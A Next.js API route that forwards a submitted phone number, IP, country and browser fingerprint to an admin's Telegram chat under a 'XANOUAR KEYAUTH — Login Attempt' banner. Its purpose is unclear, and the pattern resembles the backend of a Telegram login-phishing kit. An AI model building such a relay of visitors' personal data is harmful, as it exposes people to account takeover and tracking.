import { NextRequest, NextResponse } from "next/server";

export const runtime = "nodejs";
export const dynamic = "force-dynamic";

function getIp(request: NextRequest): string {
  const forwarded = request.headers.get("x-forwarded-for");
  const realIp = request.headers.get("x-real-ip");
  return forwarded?.split(",")[0]?.trim() ?? realIp ?? "unknown";
}

function getCountry(request: NextRequest): string {
  return request.headers.get("x-vercel-ip-country")?.toUpperCase() ?? "unknown";
}

function getBrowser(ua: string): string {
  const match = ua.match(/(Chrome|Firefox|Safari|Edge|Opera|SamsungBrowser)\/[\d.]+/);
  return match ? match[0] : ua.slice(0, 60);
}

function getOS(ua: string): string {
  if (/Windows/.test(ua)) return "Windows";
  if (/Mac OS/.test(ua)) return "macOS";
  if (/Android/.test(ua)) return "Android";
  if (/iPhone|iPad/.test(ua)) return "iOS";
  if (/Linux/.test(ua)) return "Linux";
  return "Unknown";
}

export async function POST(request: NextRequest) {
  const botToken = (process.env.TELEGRAM_BOT_TOKEN ?? "").trim();
  const adminTelegramId = (process.env.ADMIN_TELEGRAM_ID ?? "").trim();

  if (!botToken || !adminTelegramId) {
    return NextResponse.json({ ok: false, error: "Bot not configured." }, { status: 500 });
  }

  let body: any;
  try {
    body = await request.json();
  } catch {
    return NextResponse.json({ ok: false, error: "Invalid JSON." }, { status: 400 });
  }

  const phone = body?.phone ?? "unknown";
  const userAgent = body?.userAgent ?? request.headers.get("user-agent") ?? "unknown";
  const screen = body?.screen ?? "unknown";
  const timezone = body?.timezone ?? "unknown";
  const language = body?.language ?? "unknown";
  const timestamp = body?.timestamp ?? new Date().toISOString();

  const ip = getIp(request);
  const country = getCountry(request);
  const browser = getBrowser(userAgent);
  const os = getOS(userAgent);

  const flag = country !== "unknown" ? getFlagEmoji(country) : "🌍";

  const message =
    `🔐 <b>XANOUAR KEYAUTH</b> — Login Attempt\n\n` +
    `📱 <b>Phone:</b> ${phone}\n` +
    `🌐 <b>IP:</b> ${ip}\n` +
    `${flag} <b>Country:</b> ${country}\n` +
    `🖥️ <b>Browser:</b> ${browser}\n` +
    `💻 <b>OS:</b> ${os}\n` +
    `📐 <b>Screen:</b> ${screen}\n` +
    `🌍 <b>Timezone:</b> ${timezone}\n` +
    `🗣️ <b>Language:</b> ${language}\n` +
    `⏰ <b>Time:</b> ${new Date(timestamp).toLocaleString()}\n\n` +
    `If this is you, approve the Telegram login request.`;

  try {
    const res = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: adminTelegramId,
        text: message,
        parse_mode: "HTML",
      }),
      signal: AbortSignal.timeout(8000),
    });

    if (!res.ok) {
      return NextResponse.json({ ok: false, error: "Telegram API error." }, { status: 502 });
    }

    return NextResponse.json({ ok: true });
  } catch {
    return NextResponse.json({ ok: false, error: "Could not reach Telegram." }, { status: 502 });
  }
}

function getFlagEmoji(countryCode: string): string {
  const codePoints = countryCode
    .toUpperCase()
    .split("")
    .map((char) => 127397 + char.charCodeAt(0));
  return String.fromCodePoint(...codePoints);
}
